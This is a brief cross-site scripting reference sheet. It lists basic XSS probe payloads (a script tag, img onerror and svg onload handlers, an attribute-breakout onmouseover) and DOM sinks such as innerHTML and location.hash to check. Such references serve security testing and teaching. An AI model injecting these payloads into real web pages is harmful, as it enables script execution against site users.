# XSS - Cross-Site Scripting Reference
Tags: XSS, cross-site scripting, reflected, stored, DOM, alert, onerror, onload, script

## Basic Payloads
- `<script>alert(1)</script>`
- Script tag blocked: `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`
- Inside attribute: `" onmouseover=alert(1) x="`

## DOM XSS
- Check JS source for `document.location`, `location.hash`, `innerHTML` sinks
